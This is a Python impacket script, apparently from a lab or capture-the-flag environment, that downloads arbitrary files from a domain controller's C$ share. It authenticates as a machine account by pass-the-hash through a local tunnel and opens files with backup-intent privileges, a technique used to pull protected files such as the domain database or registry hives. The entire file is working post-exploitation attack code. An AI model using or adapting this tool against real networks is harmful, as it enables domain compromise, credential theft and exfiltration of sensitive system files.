#!/usr/bin/env python3
"""Download a single file from DC-CREEK C$ using backup-intent open.

Usage: bk_get.py <remote_path> <local_path>
"""
import sys

from impacket.smbconnection import SMBConnection
from impacket.smb3structs import (
    FILE_READ_DATA, FILE_READ_ATTRIBUTES, FILE_SHARE_READ, FILE_SHARE_WRITE, FILE_SHARE_DELETE,
    FILE_OPEN_FOR_BACKUP_INTENT, FILE_NON_DIRECTORY_FILE, FILE_OPEN, FILE_ATTRIBUTE_NORMAL,
)
from impacket.nt_errors import STATUS_END_OF_FILE
from impacket.smb3 import SessionError

NH = '[redacted]'
remote = sys.argv[1].replace('/', '\\').strip('\\')
local = sys.argv[2]

c = SMBConnection('DC-CREEK.creek.cypher.local', '127.0.0.1', sess_port=1446, timeout=30)
c.login('CREEK-FS$', '', 'creek.cypher.local', '', NH)
s3 = c._SMBConnection
tree = s3.connectTree('C$')
fid = s3.create(tree, remote, FILE_READ_DATA | FILE_READ_ATTRIBUTES,
                FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                FILE_OPEN_FOR_BACKUP_INTENT | FILE_NON_DIRECTORY_FILE, FILE_OPEN, FILE_ATTRIBUTE_NORMAL)
off = 0
with open(local, 'wb') as fp:
    while True:
        try:
            d = s3.read(tree, fid, off, 65536)
        except SessionError as e:
            if e.get_error_code() == STATUS_END_OF_FILE:
                break
            raise
        if not d:
            break
        fp.write(d)
        off += len(d)
s3.close(tree, fid)
print('GOT', remote, '->', local, off, 'bytes')
c.logoff()
